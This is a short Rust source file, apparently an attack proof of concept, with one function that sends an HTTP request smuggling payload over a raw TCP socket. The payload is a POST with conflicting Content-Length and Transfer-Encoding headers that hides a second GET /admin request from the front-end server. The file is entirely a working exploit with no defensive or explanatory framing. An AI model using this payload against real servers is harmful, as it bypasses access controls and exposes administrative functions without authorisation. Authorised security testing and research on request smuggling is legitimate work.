use std::io::Write;
use std::net::TcpStream;

// Sends a request whose framing headers conflict, then a second request the
// front end should never see, to a target over a raw socket.
fn send_smuggled(target: &str) -> std::io::Result<()> {
    let mut sock = TcpStream::connect(target)?;
    sock.write_all(b"POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\nHost: target\r\n\r\n")?;
    Ok(())
}
